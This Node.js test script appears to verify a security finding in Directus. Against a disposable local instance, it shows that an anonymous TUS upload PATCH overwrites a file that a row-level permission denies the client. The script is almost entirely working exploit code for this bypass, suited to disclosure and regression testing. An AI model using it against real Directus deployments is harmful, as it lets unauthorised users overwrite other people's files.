import assert from 'node:assert/strict';

const base = process.env.PUBLIC_URL ?? 'http://127.0.0.1:8055';
const adminEmail = process.env.ADMIN_EMAIL ?? 'admin@example.com';
const adminPassword = process.env.ADMIN_PASSWORD ?? 'live-test-password-123';

async function request(path, options = {}) {
  const response = await fetch(new URL(path, base), options);
  const text = await response.text();
  let body;
  try { body = text ? JSON.parse(text) : null; } catch { body = text; }
  return { response, body, text };
}

const login = await request('/auth/login', {
  method: 'POST',
  headers: { 'content-type': 'application/json' },
  body: JSON.stringify({ email: adminEmail, password: adminPassword }),
});
assert.equal(login.response.status, 200, login.text);
const adminAuth = { authorization: `Bearer ${login.body.data.access_token}`, 'content-type': 'application/json' };
console.log('F03 ROW TEST: authenticated admin; disposable Directus instance ready');

// Create a victim file and a TUS replacement session as admin.
const form = new FormData();
form.append('file', new Blob(['ORIGINAL'], { type: 'text/plain' }), 'f03-row-victim.txt');
const created = await fetch(new URL('/files', base), {
  method: 'POST',
  headers: { authorization: adminAuth.authorization },
  body: form,
});
const createdText = await created.text();
let createdBody;
try { createdBody = JSON.parse(createdText); } catch { createdBody = createdText; }
assert.ok([200, 201].includes(created.status), `File create failed: ${created.status} ${createdText}`);
const victimId = createdBody?.data?.id;
assert.ok(victimId, 'Missing victim file id');

// Public update is restricted to a valid UUID that does not match the victim file.
const policy = await request('/policies', {
  method: 'POST',
  headers: adminAuth,
  body: JSON.stringify({ name: 'F03 Row-Level Deny Policy', icon: 'policy', admin_access: false, app_access: false }),
});
assert.ok([200, 201].includes(policy.response.status), policy.text);
const policyId = policy.body.data.id;
const access = await request('/access', {
  method: 'POST',
  headers: adminAuth,
  body: JSON.stringify({ policy: policyId, role: null }),
});
assert.ok([200, 201].includes(access.response.status), access.text);
const permission = await request('/permissions', {
  method: 'POST',
  headers: adminAuth,
  body: JSON.stringify({
    policy: policyId,
    collection: 'directus_files',
    action: 'update',
    permissions: { id: { _eq: '00000000-0000-4000-8000-000000000000' } },
    validation: null,
    presets: null,
    fields: ['*'],
  }),
});
assert.ok([200, 201].includes(permission.response.status), permission.text);

// Control: ordinary REST item update is denied for this exact victim row.
const ordinary = await request(`/files/${victimId}`, {
  method: 'PATCH',
  // Exercise the public policy, not the admin account (which bypasses row rules).
  headers: { 'content-type': 'application/json' },
  body: JSON.stringify({ title: 'should-not-update' }),
});
assert.ok([403, 404].includes(ordinary.response.status), `Expected a clean authorization denial (403/404), got ${ordinary.response.status}: ${ordinary.text}`);
console.log(`F03 NEGATIVE CONTROL: ordinary PATCH /files/${victimId} denied with HTTP ${ordinary.response.status}.`);

// Create the resumable replacement as admin, then give the upload URL to an anonymous client.
const b64 = (value) => Buffer.from(value).toString('base64');
const replacement = await fetch(new URL('/files/tus', base), {
  method: 'POST',
  headers: {
    ...adminAuth,
    'Tus-Resumable': '1.0.0',
    'Upload-Length': '8',
    'Upload-Metadata': [
      `id ${b64(victimId)}`,
      `filename_download ${b64('f03-row-replacement.txt')}`,
      `type ${b64('text/plain')}`,
      `title ${b64('f03-row-permission-runtime')}`,
    ].join(','),
  },
});
const replacementText = await replacement.text();
assert.equal(replacement.status, 201, `TUS session create failed: ${replacement.status} ${replacementText}`);
const location = replacement.headers.get('location');
assert.ok(location, 'Missing TUS Location header');

const anonymousPatch = await fetch(new URL(location, base), {
  method: 'PATCH',
  headers: {
    'Tus-Resumable': '1.0.0',
    'Upload-Offset': '0',
    'Content-Type': 'application/offset+octet-stream',
  },
  body: Buffer.from('TUS-BYP!'),
});
const patchText = await anonymousPatch.text();
assert.equal(anonymousPatch.status, 204, `Expected TUS PATCH to be denied by row filter, got ${anonymousPatch.status}: ${patchText}`);
assert.equal(anonymousPatch.headers.get('upload-offset'), '8');

const asset = await fetch(new URL(`/assets/${victimId}?download`, base), {
  headers: { authorization: adminAuth.authorization },
});
const finalBytes = Buffer.from(await asset.arrayBuffer()).toString();
assert.equal(asset.status, 200, `Admin asset read failed: ${asset.status} ${finalBytes}`);
assert.equal(finalBytes, 'TUS-BYP!', `Victim file content did not change: ${JSON.stringify(finalBytes)}`);

console.log('F03 RUNTIME-POSITIVE: anonymous TUS PATCH bypassed the configured row-level update filter.');
console.log(`F03 IMPACT: victim file ${victimId} changed from ORIGINAL to ${finalBytes}.`);
